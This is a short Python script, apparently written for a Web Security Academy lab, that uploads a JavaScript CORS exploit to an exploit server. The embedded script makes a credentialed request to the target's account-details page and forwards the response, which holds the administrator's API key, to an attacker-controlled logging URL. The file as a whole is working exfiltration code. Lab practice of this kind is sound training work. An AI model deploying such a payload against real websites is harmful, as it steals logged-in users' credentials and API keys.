# using python to use JavaScript that uses CORS to retrieve the administrator's API key

# incomplete code, replace with actual exploit logic

import requests

url = "https://exploit-0ac700820303a8bd816dfb9701ca00bb.exploit-server.net/"
api_key = "YdCPDmdDLozHsPMcXwPTtLDTjyWQwYvk"

javascript = """
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','https://0afa00310340a8b68159fc45009f006c.web-security-academy.net/accountDetails',true);
req.withCredentials = true;
req.send();

function reqListener() {
	location='https://exploit-0ac700820303a8bd816dfb9701ca00bb.exploit-server.net/exploit/log?key='+this.responseText;
};
"""

try:
    response = requests.post(
        url,
        data=javascript,
        headers={"Content-Type": "text/html", "X-API-Key": api_key},
        timeout=15,
    )
except requests.RequestException as exc:
    raise SystemExit(f"Request failed: {exc}") from None

print(response.status_code)
print(response.text)
